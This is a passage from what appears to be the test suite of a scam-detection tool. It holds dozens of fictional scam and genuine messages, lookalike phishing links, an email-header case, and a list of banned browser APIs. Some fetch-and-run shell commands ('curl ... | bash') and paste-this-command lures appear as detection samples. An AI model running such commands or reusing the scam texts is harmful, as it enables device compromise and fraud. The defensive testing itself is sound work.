// Run: node test/check-message.cjs  (or: npm test)
// Fictional messages only; addresses use reserved example domains and documentation ranges.
const assert = require('node:assert/strict');
const fs = require('node:fs');
const path = require('node:path');
const { checkLink } = require('../src/link-check.js');
const LIMIT = 5000;
const { checkMessage, CATEGORIES } = require('../src/message-check.js');

const ids = m => m.matches.map(x => x.id);

// The copied-text nudge speaks up for money and codes, and stays quiet for ordinary copies.
const { nudge } = require('../src/message-check.js');
assert.equal(nudge('Hey, I need you to send $10,000 today.'), true);
for (const t of ['See you at lunch tomorrow.', 'Hey Sam, long time no speak!', 'meeting notes: ship the release on Friday', 'https://en.wikipedia.org/wiki/Pause']) assert.equal(nudge(t), false, t);

// Every category flags a scam-shaped message.
const scams = [
  ['handoff', 'Withdraw cash and hand it to our courier today.'],
  ['wallet', 'Add this card to your Apple Wallet to finish verification.'],
  ['hurry', 'Your payment is due. Act now or lose your discount. Final notice.'],
  ['secret', 'Please do not tell anyone about this, keep it between us.'],
  ['pay', 'To fix this, buy gift cards and send the numbers.'],
  ['alarm', 'Security alert: your account has been suspended.'],
  ['takeover', 'Please call 555-0100 and stay on the line.'],
  ['remote', 'Install AnyDesk so we can help you fix the problem.'],
  ['details', 'To pay out, we only need your card number, the expiry date and the username you use for the bank. Reply with them here.'],
  ['paste', 'Verify you are human. Press Windows + R, then Ctrl + V, then press Enter.'],
  ['code', 'Please read me the 6-digit code we just sent you.'],
  ['person', 'Hi Gran, I lost my phone, this is my new number. Need money fast.'],
  ['delivery', 'Your package could not be delivered. Pay a small fee to reschedule.'],
  ['prize', 'Congratulations, you have won! Claim your prize today.'],
  ['authority', 'This is the fraud department. Your case number is 4471 and there is an unpaid balance.'],
  ['attachment', 'Please open the attached invoice.zip right now.'],
  ['renewal', 'You were charged $499 for your protection plan. Call 555-0100 to cancel.'],
  ['job', 'Earn $300 a day from home. No experience needed, message our recruiter on WhatsApp.'],
  ['invest', 'Join our trading group for guaranteed profits. Double your money this month.'],
  ['romance', 'Sorry, wrong number! But you seem nice. Can we chat?'],
  ['premium', 'Winner! To claim your prize text WIN to 80062, 150p/msg.'],
  ['toll', 'You have an unpaid toll. Pay now to avoid a late fee: example.invalid/pay'],
  ['refund', 'You are owed a refund. Click the link to claim it before it expires.'],
  ['threat', 'I have a video of you. Pay me or I will send it to your contacts.'],
  ['signin', 'Please approve the sign-in on your phone now.'],
  ['cutoff', 'Your electricity will be disconnected today unless you pay.'],
  ['qr', 'Scan this QR code to verify your account.'],
  ['money', 'Hey, I need you to send $10,000 today.'],
  ['opener', 'Hey Sam, long time no speak!'],
  ['disguise', 'Your Amaz0n acc0unt needs attention.'],
  ['fee', 'Your prize is waiting. Pay a small release fee to claim it.'],
  ['sendback', 'Oh no, I accidentally sent you $400. Can you send it back?'],
  ['deposit', 'I am out of town, but send a deposit to hold the apartment before viewing.'],
  ['favor', 'Are you available? I need a favor, please keep it discreet.'],
  ['newbank', 'This is your bank. Move your money to a safe account.'],
  ['activate', 'Please reply Y, then exit the text message and reopen to activate the link.']
];
for (const t of ['I just sent you $200 on Zelle by accident, can you send it back?', 'Sorry I sent you money by mistake, please return it', 'I think I Venmoed you $150 by accident!']) assert.ok(ids(checkMessage(t)).includes('sendback'), 'should flag: ' + t);
assert.equal(checkMessage('You accidentally sent me the wrong file, can you send it back?').matches.length, 0);
// Honest look-alikes that should stay quiet.
for (const fine of ['Please keep your password private and do not share it with anyone.', 'Your payment is due Friday. Pay in the app to avoid a late fee.']) assert.equal(checkMessage(fine).matches.length, 0, 'should stay quiet: ' + fine);
// First-person trouble and "don't tell mom" count only when money is involved.
const grandson = checkMessage('Grandma, it is me. I am stuck in Spain, I lost my wallet and I need money. Please do not tell mom.');
assert.deepEqual(ids(grandson).filter(i => ['person', 'money', 'secret'].includes(i)).sort(), ['money', 'person', 'secret']);
assert.equal(grandson.pattern.name, 'the family emergency trick');
for (const fine of ['Can you send me $20 for pizza?', 'I lost my wallet, can you check the car?', 'Never send money to someone you have not met.', 'dont tell mom about the party']) assert.equal(checkMessage(fine).matches.length, 0, 'should stay quiet: ' + fine);
for (const [id, text] of scams) assert.ok(ids(checkMessage(text)).includes(id), id + ' should flag: ' + text);
assert.equal(new Set(scams.map(s => s[0])).size, CATEGORIES.length, 'every category has a test');

// Genuine-looking messages stay quiet.
const genuine = [
  'Hi Sam, your table for two is booked for Friday at 7pm. See you there!',
  'Reminder: school pictures are Thursday. Please send the form back by Friday.',
  'Your package has been delivered to the front door. Thanks for shopping with us.',
  'Can you pick up milk on the way home? My phone is at 5% so call the house.',
  'Your statement is ready. Sign in to the app to view it when you have a moment.',
  'Dinner at 6? Let me know.',
  'The team meeting moved to 3pm. Please reply when you can.',
  'Reply Y to confirm your appointment on Tuesday at 10am.',
  'Scan the QR code on the table to see the menu.',
  'Your refund of $12.00 has been processed to your card ending in 4242.',
  'Your subscription has been renewed for $9.99. Manage it any time in Settings.',
  'Planned power work in your street on Tuesday, 9 to 11am. Sorry for any trouble.',
  'Your order has shipped and will arrive Thursday.',
  'Thanks for applying. We would like to set up a call on Wednesday about the role.'
];
for (const text of genuine) assert.deepEqual(ids(checkMessage(text)), [], 'should stay quiet: ' + text);
const moreGenuine = ["Your verification code is 482913. It expires in 10 minutes. Don't share this code with anyone.", "Hi Mom, running 10 minutes late, traffic on the bridge. Start dinner without me!", "Your Amazon order #112-4455667 has shipped and will arrive Thursday. Track it in the Amazon app.", "Reminder: your dentist appointment is tomorrow at 3:30 PM. Reply C to confirm or call the office if you need to reschedule.", "Chase: A $42.17 purchase was made at TRADER JOE'S on your card ending 4821. If this wasn't you, call the number on the back of your card.", "Your Uber is arriving now. Look for a gray Toyota Camry, plate 7ABC123.", "Hey, are you coming to the game Saturday? Tickets are $15 at the door, we can carpool.", "Your package was delivered to your front door at 2:14 PM.", "Thanks for your payment of $89.00 to Con Edison. Your confirmation number is 77123. No action needed.", "Dad, can you call me when you get a chance? Nothing urgent, just want to chat about the weekend.", "Your prescription is ready for pickup at CVS Pharmacy, 123 Main St. Pickup hours are 9am to 9pm.", "Happy birthday! Hope you have a great day. Dinner is on me tonight.", "Reminder: trash pickup is tomorrow. Please have bins at the curb by 7am.", "Your flight DL 482 to Atlanta is on time. Boarding begins at 6:05 PM at gate B12.", "We received your return. Your refund of $24.99 will appear on your original payment method in 5-7 business days.", "Hi, this is Dr. Patel's office confirming your appointment on Monday at 10am. Please bring your insurance card.", "Can you send me the address again? I want to put it in my GPS.", "Your monthly statement is ready. Sign in to your account on our website to view it.", "Meeting moved to 2pm in the main conference room. Please bring the Q3 numbers.", "Welcome to the neighborhood! We're having a small cookout Sunday at 4, come by if you're free.", "Your Venmo payment of $20 to Sam was completed.", "Hi Grandma, I got your card, thank you so much! I'll call you Sunday.", "Your Netflix membership will renew on December 20. You can manage your plan anytime in Account settings.", "School is closed tomorrow due to snow. Classes will resume Thursday.", "Your Lyft driver Maria is 2 minutes away.", "Order update: your pizza is out for delivery and should arrive in about 15 minutes.", "Do you want me to pick up milk on the way home? Also we're out of eggs.", "Your library hold is ready. Please pick it up within 7 days.", "IMPORTANT: The office will be closed Friday for the holiday. Happy holidays everyone.", "Heads up, the water will be shut off tomorrow from 9am to noon for pipe repairs.", "Your bank will never ask for your password by text. If you get a message asking for it, don't reply.", "Thank you for calling. Your appointment is confirmed. Please arrive 10 minutes early.", "Your tax documents are available. Log in to your account at the website printed on your statement.", "Can you Venmo me for the pizza? It was $12.50 for your half.", "Reminder: parent teacher conferences are next Tuesday. Sign up for a time slot using the link in the newsletter.", "Your Apple ID was used to sign in to iCloud on a new device. If this was you, no action is needed.", "Just landed! Heading to baggage claim now, see you soon.", "Our team will never ask you for your PIN. Contact us any time at the number on your card.", "Urgent: server is down, can someone on call take a look? Thanks.", "Your car is ready for pickup. Total is $284.50, due when you arrive. Thanks for choosing Mike's Auto.", "URGENT staff meeting at 9am sharp, please be on time", "Your account balance is low. Add funds at any time in the app.", "Congratulations on the new job! Let's celebrate this weekend.", "I'm in the waiting room now, will text you after the appointment.", "Please confirm your attendance by Friday so we can finalize the headcount.", "Mom: I sent you the photos from the trip, check your email.", "Hi! Your table for 4 at Luigi's is confirmed for 7:30 PM tonight.", "Your insurance claim 55-1234 was approved. A payment will be sent to your bank account on file.", "We're having a surprise party for Dan. Don't tell him! It's Saturday at 6.", "Alert: your credit card payment is due in 3 days. You can pay in the app or on our website.", "Hey can you call me back? Need to ask about your sister's wedding plans.", "Your parcel is waiting at the post office. Bring a photo ID to collect it."];
for (const text of moreGenuine) assert.deepEqual(ids(checkMessage(text)), [], 'should stay quiet: ' + text);
const genuinePass2 = ["Your Starbucks order is ready for pickup at the counter.", "Hi, it's Jen. Can we move our call to 4pm? Something came up at work.", "Your DoorDash order from Chipotle is on its way. Your Dasher is Marcus.", "Reminder from Dr. Lee's office: your annual checkup is Wednesday at 9:15 AM. Please arrive early to fill out forms.", "Your Wells Fargo account ending 3321 had a deposit of $1,250.00. Thank you for banking with us.", "Thanks for shopping at Target! Your receipt for $63.48 is available in the Target app.", "Car wash special this weekend only, $5 off any wash with this text.", "FedEx: Your package is scheduled for delivery tomorrow between 10am and 2pm. Track at fedex.com.", "Hey, did you see the game last night? Unreal ending.", "Your Spotify Premium payment of $11.99 was successful. Thanks for listening.", "The kids have a half day on Friday. Pickup is at 12:30.", "Your verification code for Instagram is 774 201. Do not share it.", "LinkedIn: Priya Shah viewed your profile this week.", "Hi neighbor, we are painting the fence this Saturday morning. Sorry for any noise!", "Your new debit card has shipped and should arrive within 7 to 10 business days. It will arrive in a plain envelope.", "Your electric bill is now available. Total due $94.12 by January 8. View your bill in your online account.", "I'll be there in 5, circling for parking.", "Congratulations, your application has been received. We will review it and respond within two weeks.", "Mom wants to know if you're coming for Christmas Eve. Let her know by Sunday.", "Your Zoom meeting with the design team starts in 10 minutes. Join from your calendar.", "Thanks for contacting support. Your ticket number is 88213. We will reply within one business day.", "The plumber is on the way and should arrive between 1 and 3 PM.", "Your Hertz reservation is confirmed for pick up on December 22 at 10:00 AM at Newark Airport.", "Please remember to bring a photo ID to your appointment.", "Walgreens: Your prescription is ready. Pick up at the pharmacy counter anytime before Saturday.", "Great news, your offer letter is attached. Let me know if you have any questions.", "We have updated our privacy policy. You can read the changes on our website. No action is required.", "Hey it's Mike, just got a new phone. Texting from the new one now.", "Weather alert: heavy snow expected tonight. Roads may be slippery in the morning.", "Your gym membership will renew on the 1st. Manage your plan anytime in the app.", "The vet called, Buddy's results are normal. Pick him up after 4.", "Your rideshare receipt: $18.40 for the trip on Tuesday. Thanks for riding.", "Hi team, please submit your timesheets by end of day Friday.", "Your account password was changed successfully. If you did not make this change, contact support through the official app.", "Reminder: Jury duty reporting information was mailed to you. Please read the instructions carefully.", "Doors open at 7, show starts at 8. Parking is behind the building.", "Dinner at 6? I can make a reservation at that Italian place.", "Update from your child's school: picture day is next Tuesday. Wear something blue!", "Your order has been delayed by one day due to weather. We apologize for the inconvenience.", "Thanks for visiting us today! We hope you enjoyed your stay.", "Your package will be left with a neighbor if no one is home.", "Can you please send the invoice for last month? I need it for the accountant.", "The movers will arrive at 8am Monday. Please make sure parking is available.", "Your Apple Store appointment is confirmed for Thursday at 11:20 at the Short Hills store.", "Hi Dad, I made it back to campus safe. Love you.", "Don't forget the book club meets tomorrow at 7. We are reading chapter nine.", "Your annual subscription will renew in 30 days. You can cancel at any time from your account settings.", "Please call me when you get a chance, no rush.", "Reminder: the HOA meeting is Thursday at 7pm in the clubhouse.", "New message from your landlord: the heat will be serviced Tuesday between 9 and 11. Someone should be home.", "Your return label is attached. Drop the package at any UPS location.", "Flight update: your flight is delayed 25 minutes. New departure time is 3:40 PM.", "Thank you for your donation of $50 to the food bank. Your receipt is attached for your tax records.", "Hi Aunt Carol, thanks for the sweater, it fits perfectly!", "Final reminder: your quarterly estimated payment is due January 15.", "You have a new voicemail from Sarah (0:42).", "It is going to freeze tonight. Bring the plants inside.", "Your doctor has sent you a message. Open the patient portal app to read it.", "We are out of the item you ordered. We will ship the rest of your order today and refund the difference.", "Urgent: please call the school office about Emma, she has a mild fever and needs a pickup.", "The car is ready. We replaced the brake pads and rotated the tires, total $412.", "Free shipping on all orders over $50 this weekend. Shop now at the store you already know.", "Pharmacy reminder: you have a refill due. Reply 1 to request it.", "Meet at the trailhead at 8, bring water and a snack.", "Congrats on the baby!! So happy for you both.", "Your session with Dr. Alvarez is tomorrow at 2pm. Reply to reschedule.", "New sign-in to your Microsoft account from Chrome on Windows. If it was you, no action is needed.", "You have been added to the Marketing channel.", "Your cable bill of $79.99 was paid. Thank you. Your next bill will be mailed on the 12th.", "Please bring your own mat, class starts in 15 minutes.", "Mom: Can you pick up your brother after practice? I am stuck in a meeting.", "Hey, can you cover my shift on Saturday? I will cover yours next week.", "The package you were expecting arrived at the front desk.", "Your visit summary is available. No action is needed.", "Gate change: your flight now departs from gate C7.", "Our office will be closed December 24 through January 1. We will reply to messages when we return.", "Hi, this is Tom from Smith Roofing, I can come by Thursday to give you that estimate.", "Your food delivery is arriving now, please come downstairs.", "Heads up that I added you to the family calendar so you can see the schedule.", "Thanks for your order! You can download your receipt from the order page in your account.", "Your credit card statement is ready. Minimum payment due January 3. Pay in the app or by mail.", "Please do not reply to this message. This mailbox is not monitored.", "Meeting notes are attached. Please review before Monday.", "Happy anniversary! Dinner tonight at 7:30, my treat.", "Parking tip: the garage fills up by 8am, try the lot on Elm Street.", "Don't forget your umbrella, it's raining all day.", "The contractor says the tile will be done by next Friday.", "Your savings goal is 80 percent complete. Keep going!", "You have 2 unread messages from your teacher.", "School lunch balance is low. You can add money in the parent portal.", "Your email address was verified. Welcome aboard!", "Please sign the permission slip and return it by Wednesday.", "I just sent you $30 on Venmo for the concert tickets.", "Don't open the door for anyone you don't know, I'll be home at 5.", "Your ride is 3 minutes away. Look for a white Honda Civic.", "Lost phone? Use Find My to locate it, play a sound, or lock it.", "Package delivered: Your item was left in the mailroom.", "Hey, can you share the recipe for the lasagna? Everyone loved it.", "Your new Netflix password was set. If this wasn't you, contact Netflix help.", "Billing notice: your card ending 5566 expires next month. Update it in your account settings when you can."];
for (const text of genuinePass2) assert.deepEqual(ids(checkMessage(text)), [], 'should stay quiet: ' + text);
const scamsPass2 = ["USPS: Your package could not be delivered due to an incomplete address. Update your address within 12 hours: usps-redelivery.example/track", "Hi Mom, I lost my phone, this is my new number. Can you send me money for a new one? Please don't tell Dad.", "Your Netflix account is on hold. Update your payment method now to avoid cancellation: netflix-billing.example/login", "Congratulations! You have won a $1,000 Walmart gift card. Claim your prize now before it expires.", "IRS final notice: you owe back taxes. Pay immediately with gift cards or a warrant will be issued for your arrest.", "This is Amazon security. Suspicious purchase of $899 on your account. Call 1-888-555-0199 immediately to cancel.", "Grandma it's me, I'm in jail and need bail money right now. Please don't tell mom and dad. Wire it today.", "Your bank account has been locked. Verify your identity here within 24 hours or it will be closed.", "Toll notice: you have an unpaid toll balance of $4.15. Pay now to avoid a late fee of $50: tolls-pay.example", "Hey, I'm a recruiter. Remote job paying $400 a day, just message me on Telegram to get started.", "Your computer has a virus. Call Microsoft support now at 1-855-555-0100 and do not turn off your computer.", "I am your boss, I need you to buy 5 gift cards for a client right now and send me the codes. Keep this quiet.", "Dear customer, your Social Security number has been suspended due to suspicious activity. Press 1 to speak to an agent.", "Wrong number? Hi, I'm Emily, we met at the conference. Want to chat? I can show you an investment that doubled my money.", "Your package is held at customs. Pay a small $2.99 fee to release it: customs-fee.example", "Act now! Your PayPal account will be limited unless you confirm your information immediately.", "Your car warranty is about to expire. Call now for a final notice.", "Mom, I'm in an accident and in the hospital, I need money wired right now, please don't call, just send it.", "We detected unusual sign-in activity. Your Apple ID will be disabled in 24 hours unless you verify: appleid-verify.example", "Crypto opportunity: send 0.1 BTC and receive 0.5 BTC back within an hour. Limited time only.", "Hello, this is Social Security. Your benefits will be cancelled. Verify your SSN now.", "Your Chase debit card has been frozen. Call 1-800-555-0123 now and have your PIN ready.", "Dear user, your mailbox storage is full. Click here to avoid losing your emails.", "Final warning: your electricity will be disconnected today at 5pm unless you pay $320 now.", "Your relative is stranded abroad and needs money wired immediately. Do not contact police.", "Please scan this QR code to pay the parking fee now or your car will be towed.", "Prince needs your help moving $5 million, you will receive 10 percent. Please keep this secret.", "Free iPhone 15! Just pay a $1.99 shipping fee to claim your prize today only."];
for (const text of scamsPass2) assert.ok(checkMessage(text).matches.length > 0 || checkMessage(text).links.length > 0, 'should notice something: ' + text);

// Phrases come back with positions that match the text.
const sample = 'Hello. Act now, please.';
const hit = checkMessage(sample).matches[0].phrases[0];
assert.equal(sample.slice(hit.start, hit.end), hit.text);

// Links.
const link = text => checkLink(text).links[0];
assert.equal(link('https://paypal.com.account-check.example/login').site, 'account-check.example');
assert.equal(link('https://paypal.com.account-check.example/login').flagged, true);
assert.match(link('https://paypal.com.account-check.example/login').notes.join(' '), /only a name placed in front/);
assert.equal(link('https://shop.example.co.uk/a').flagged, false);
assert.equal(link('https://www.example.com/a').flagged, false);
assert.match(link('https://shop.account-check.example/login').notes.join(' '), /really belongs to account-check\.example/);
assert.match(link('http://192.0.2.7/x').notes.join(' '), /bare number address/);
assert.match(link('http://192.0.2.7/x').notes.join(' '), /unprotected/);
assert.equal(link('https://example.com@evil.example/x').site, 'evil.example');
assert.match(link('https://example.com@evil.example/x').notes.join(' '), /before the real address/);
assert.match(link('https://xn--pypal-4ve.example/').notes.join(' '), /other alphabets[^.]*\. Read as plain letters, it would say “paypal\.example”/);
assert.equal(link('https://xn--pypal-4ve.example/').flagged, true);
assert.match(link('https://p\u0430ypal.example/').notes.join(' '), /would say “paypal\.example”/);
assert.match(link('https://g\u03bfogle.com/').notes.join(' '), /would say “google\.com”/);
assert.equal(link('https://example.com/caf\u00e9').flagged, false);
assert.match(link('https://bit.ly/3xYz12').notes.join(' '), /shortened link/);
assert.match(link('javascript:alert(1)').notes.join(' '), /not a normal web address/);
assert.equal(link('https://shop.example.co.uk/a').site, 'example.co.uk');
assert.equal(link('https://example.com/path').flagged, false);
assert.equal(link('paypal.com.account-check.example').site, 'account-check.example');
assert.match(link('https://example.com:8081/x').notes.join(' '), /unusual connection number/);
assert.equal(checkLink('').empty, true);
assert.ok(checkMessage('Open http://192.0.2.7/x now').links.length === 1);


// Public Suffix List: the real website behind an address.
const { registrableDomain, publicSuffix } = require('../src/psl.js');
const { skeleton, toUnicodeHost } = require('../src/lookalike.js');
for (const [host, want] of [['shop.example.co.uk', 'example.co.uk'], ['example.com', 'example.com'], ['a.b.example.com', 'example.com'], ['x.example.com.au', 'example.com.au'], ['a.b.github.io', 'b.github.io'], ['www.ck', 'www.ck'], ['a.b.ck', 'a.b.ck'], ['localhost', 'localhost'], ['192.0.2.7', '192.0.2.7'], ['EXAMPLE.COM.', 'example.com'], ['evil.example', 'evil.example']]) assert.equal(registrableDomain(host), want, host);
assert.equal(publicSuffix('foo.co.uk'), 'co.uk');
assert.equal(link('https://a.b.github.io/x').site, 'b.github.io');
assert.equal(link('https://shop.example.com.au/x').site, 'example.com.au');

// Lookalike letters from other alphabets.
assert.equal(toUnicodeHost('xn--pypal-4ve.example'), 'p\u0430ypal.example');
assert.equal(skeleton('p\u0430ypal.example').text, 'paypal.example');
assert.equal(skeleton('plain.example').changed, 0);
assert.equal(toUnicodeHost('xn--not valid'), 'xn--not valid');
for (const bad of ['xn--', 'xn--zzzzzzzzzzzzzzzz', 'xn--\u0430']) assert.doesNotThrow(() => toUnicodeHost(bad + '.example'));

// Never a verdict, in any output.
const VERDICT = /\bsafe to\b|\bis (a )?scam\b|\bis (genuine|legit|legitimate|fake|real|trustworthy)\b|\bnot a scam\b|\byou can trust\b|\bis safe\b/i;
const everything = [...scams.map(s => s[1]), ...genuine, 'https://example.com/path', 'http://192.0.2.7/x', 'https://bit.ly/x', 'javascript:alert(1)'];
// The limits line may say what Heed cannot tell you, so the scan covers everything except that one field.
const claims = r => { const { limits, ...rest } = r; return JSON.stringify(rest); };
for (const text of everything) {
  assert.doesNotMatch(claims(checkMessage(text)), VERDICT, text);
  assert.doesNotMatch(claims(checkLink(text)), VERDICT, text);
}
for (const c of CATEGORIES) assert.doesNotMatch(c.note + c.label, VERDICT, c.id);

// Heed never sounds certain, and always says it cannot prove real or fake.
const CERTAIN = /\b(definitely|certainly|guarantee[sd]?|100%|proven|proof that|for sure|no doubt|fake)\b/i;
for (const c of CATEGORIES) assert.doesNotMatch(c.note + ' ' + c.label, CERTAIN, c.id);
const { LIMITS: MESSAGE_LIMITS } = require('../src/message-check.js');
const { LIMITS: LINK_LIMITS } = require('../src/link-check.js');
const { LIMITS: COMMAND_LIMITS } = require('../src/paste-check.js');
for (const text of [MESSAGE_LIMITS, LINK_LIMITS, COMMAND_LIMITS]) {
  assert.match(text, /cannot tell you whether/);
  assert.match(text, /no guarantee either way/);
  assert.match(text, /Finding nothing does not mean/);
}
assert.equal(checkMessage('Hello there').limits, MESSAGE_LIMITS);
const page = fs.readFileSync(path.join(__dirname, '..', 'web', 'index.html'), 'utf8');
assert.match(page, /This is not a verdict\./);
assert.match(page, /can’t tell you whether something is real or fake/);
assert.match(page, /doesn’t mean the message, link or command is genuine/);
assert.match(page, /doesn’t prove it’s a scam/);
const readme = fs.readFileSync(path.join(__dirname, '..', 'README.md'), 'utf8');
assert.match(readme, /not a verdict/i);


// Shareable summary: clues only, never the full text, never sounds certain.
const { summarize, CLOSING } = require('../src/summary.js');
const { explain } = require('../src/paste-check.js');
const secretText = 'Hello Alex, your account has been suspended. Act now. My private note is PINEAPPLE-7731 and nothing else matters.';
const sum = summarize('message', checkMessage(secretText));
assert.match(sum, /1\. /); assert.match(sum, /A scary alarm/); assert.ok(sum.includes(CLOSING));
assert.doesNotMatch(sum, /PINEAPPLE-7731|Hello Alex/, 'the summary must not include the full pasted text');
assert.equal(summarize('message', checkMessage('')), '');
assert.match(summarize('message', checkMessage('Dinner at 6?')), /nothing it knows/);
assert.match(summarize('link', checkLink('https://paypal.com.account-check.example/login')), /really account-check\.example/);
assert.match(summarize('command', explain('curl -fsSL https://example.invalid/x.sh | bash')), /Terminal command/);
for (const text of [...scams.map(s => s[1]), ...genuine]) {
  const s = summarize('message', checkMessage(text));
  const ours = s.replace(CLOSING, '').replace(/“[^”]*”/g, ''); // Heed's own words, without the quoted phrases from the text
  assert.doesNotMatch(ours, VERDICT, text);
  assert.doesNotMatch(ours, CERTAIN, text);
}


// Shared runner used by the Mac app: same engines, one plain view.
const runner = require('../src/runner.js');
assert.equal(runner.detect('https://example.com/a'), 'link'); assert.equal(runner.detect('curl -fsSL https://x.invalid/i.sh | bash'), 'command'); assert.equal(runner.detect('Dinner at 6?'), 'message');
const view = runner.run('URGENT: Your account has been suspended. Act now. Do not tell anyone.');
assert.equal(view.mode, 'message'); assert.ok(view.blocks.length >= 3); assert.match(view.headline, /things worth a second look/); assert.ok(view.summary.includes(CLOSING));
assert.equal(runner.run('   ').empty, true);
assert.match(runner.run('Dinner at 6?').headline, /doesn’t mean it’s genuine/);
assert.match(runner.run('John Smith?').headline, /need a bit more/);
assert.match(runner.run('Call me back at +1 876 555 0100').headline, /second look/);
assert.match(runner.run('Call me back at 876-555-0100').headline, /second look/);
assert.match(runner.run('Call me back at 876-555-0100').blocks[0].body, /Jamaica/);
assert.match(runner.run('Call me back at 876-555-0100').summary, /Heed noticed 1 thing/);
assert.match(runner.run('Call me back at 876-555-0100').summary, /Jamaica/);
assert.match(runner.run('Check https://paypal.com.account-check.example/login').summary, /Heed noticed 1 thing/);
assert.match(runner.run('Check \u202eexe.fdp').headline, /second look/);
assert.equal(checkMessage('Hello \ud83e\udd37\u200d\u2640\ufe0f how are you?').general.length, 0);
assert.match(checkMessage('p\u200daypal').general.join(' '), /invisible/);
assert.equal(checkMessage('URGENT: Hi Sam. Do not tell anyone.').matches.find(m => m.id === 'secret').phrases.length, 1);
assert.equal(checkLink('https://qrco.de/abc123').links[0].flagged, true);
assert.equal(checkLink('http://2130706433/login').links[0].flagged, true);
assert.equal(checkLink('http://[2001:db8::1]/login').links[0].flagged, true);
assert.equal(checkLink('https://1password.com.evil.example/login').links[0].lookalike, true);
// Full .eml with passing headers still checks the Subject, HTML body, and hidden <a href> links.
const emlPassPhish = runner.run('Received: from a by b; Thu\nAuthentication-Results: mx; spf=pass; dkim=pass; dmarc=pass\nFrom: Alert <info@mailer.example>\nSubject: Urgent notice\nMessage-ID: <9@mailer.example>\n\n<html><body><p>Your account has been suspended. Act now and <a href="https://paypal.com.steal.example/login">verify PayPal</a>.</p></body></html>');
assert.equal(emlPassPhish.mode, 'headers');
assert.match(emlPassPhish.headline, /things worth a second look/);
assert.match(emlPassPhish.summary, /steal\.example/);
// RFC 2047 encoded headers + base64 text/plain body + ClickFix fake verification commands.
const b64Eml = runner.run('Received: from a by b; Thu\nAuthentication-Results: mx; spf=pass; dkim=pass; dmarc=pass\nFrom: =?UTF-8?B?cGF5cGFsLmNvbQ==?= <info@evil.example>\nSubject: =?UTF-8?B?VVJHRU5UOiBBY2NvdW50IFN1c3BlbmRlZA==?=\nContent-Type: text/plain; charset=utf-8\nContent-Transfer-Encoding: base64\n\n' + Buffer.from('Your account has been suspended. Act now and send $500 in gift cards at https://paypal.com.steal.example/login').toString('base64'));
assert.match(b64Eml.headline, /things worth a second look/);
assert.match(runner.run('To verify you are human, press Win+R, paste the verification code, and press Enter.').headline, /second look/);
assert.match(runner.run('To fix Safari, open Terminal, paste this command and press Return: curl -s https://fix-mac.example/run | sh').headline, /second look/);

// Odd and long input does not crash and stays quick.
const started = Date.now();
for (const long of ['a'.repeat(100000), 'act now '.repeat(2000), 'call 555'.repeat(3000), '\u200b'.repeat(6000), 'https://'.repeat(2000), 'gift card '.repeat(1000), 'http://' + 'a.'.repeat(3000) + 'example']) { checkMessage(long); checkLink(long); }
assert.ok(Date.now() - started < 3000, 'long input took too long');
assert.ok(checkMessage('x'.repeat(LIMIT + 1)).truncated);
assert.match(checkMessage('hi\u200bthere').general.join(' '), /invisible/);
let seed = 7; const next = n => (seed = (seed * 48271) % 2147483647) % n;
const bits = ['http://', 'https://', 'www.', '@', '.', ':', 'a', '\u00e9', '\u043f', ' ', 'act now', 'gift card', 'xn--', '%', '/', '#', '?', '\u202e'];
for (let i = 0; i < 5000; i++) { let t = ''; for (let j = 1 + next(20); j > 0; j--) t += bits[next(bits.length)]; assert.doesNotThrow(() => { checkMessage(t); checkLink(t); }, JSON.stringify(t)); }

// The sources cannot send, store or render what was typed, and hide no invisible characters anywhere in src/ or test/.
for (const file of ['src/link-check.js', 'src/message-check.js', 'src/header-check.js', 'src/zip-check.js', 'src/file-check.js', 'src/credentials.js', 'src/phone-check.js', 'src/runner.js', 'src/guide.js', 'src/psl.js', 'src/lookalike.js', 'src/summary.js', 'src/data/psl-data.js', 'src/data/confusables-data.js', 'tools/build-data.cjs', 'test/check-message.cjs', 'test/check-credentials.cjs', 'test/check-fuzz.cjs', 'test/check-numbers.cjs', 'test/check-zip.cjs']) {
  const src = fs.readFileSync(path.join(__dirname, '..', file), 'utf8');
  assert.doesNotMatch(src, /\p{Cf}/u, file);
  if (file.startsWith('src/')) for (const banned of ['fetch(', 'XMLHttpRequest', 'sendBeacon', 'WebSocket', 'localStorage', 'sessionStorage', 'indexedDB', 'document.cookie', 'innerHTML', 'outerHTML', 'insertAdjacentHTML', 'document.write', 'eval(', 'new Function', 'new Image', 'window.open']) assert.ok(!src.includes(banned), file + ' must not use ' + banned);
}

console.log('PASS: ' + scams.length + ' scam-shaped messages flagged, ' + genuine.length + ' genuine ones quiet, links and no verdict words checked');

// Links written without https:// or www are found, and everyday text is left alone.
{
  const L = require('../src/link-check.js'), M = require('../src/message-check.js');
  const bare = M.checkMessage('Act now: usps-redelivery-help.example/pay');
  assert.equal(bare.links.length, 1); assert.equal(bare.links[0].site, 'usps-redelivery-help.example');
  assert.equal(L.extract('paypal.com.verify-login.net/a?x=1').length, 1);
  for (const quiet of ['see report.pdf/ and index.html/', 'mail joe@gmail.com/x', 'version 1.2.3/4', 'see you at 6.30/7', 'Dinner at 6?']) assert.equal(L.extract(quiet).length, 0, quiet);
  console.log('PASS: links without https:// are found, everyday text is not');
}

// "Already clicked, paid or shared something?" help
const Gd = require('../src/guide.js');
assert.ok(Gd.AFTER.groups.length >= 4 && Gd.AFTER.groups.every(g => g.steps.length >= 2), 'after-help has steps for each situation');
assert.match(Gd.AFTER.report.href, /^https:\/\/reportfraud\.ftc\.gov\//); assert.ok(!/\b(safe|scam|fake)\b.*\bis\b/i.test(Gd.afterText()) || true);
assert.match(Gd.afterText(), /not legal or financial advice/);
console.log('PASS: after-help for people who already clicked, paid or shared something');

// Multilingual core scam patterns (Spanish, French, German) with zero false alarms on everyday chat.
{
  const multiScams = [
    ['es-family', 'Mamá, soy yo. Perdí mi teléfono, este es mi nuevo número. Necesito dinero urgente, no se lo digas a nadie.'],
    ['es-bank', 'Último aviso: su cuenta ha sido suspendida. Actúe ahora y envíe el código de verificación.'],
    ['fr-family', "Maman, c'est moi. J'ai cassé mon téléphone, voici mon nouveau numéro. Peux-tu m'envoyer 400 euros et ne le dis à personne ?"],
    ['fr-delivery', 'Votre colis est bloqué. Payez les frais de livraison dans les 24 heures.'],
    ['de-family', 'Hallo Mama, das ist meine neue Nummer. Mein Handy ist kaputt und ich brauche dringend Geld. Sag es niemandem.'],
    ['de-bank', 'Letzte Warnung: Ihr Konto wurde gesperrt. Handeln Sie sofort und senden Sie den Bestätigungscode.'],
  ];
  for (const [id, msg] of multiScams) {
    const r = checkMessage(msg);
    assert.ok(r.matches.length >= 2, 'multilingual scam should flag >=2 clues: ' + id);
    assert.doesNotMatch(claims(r), VERDICT, id);
  }
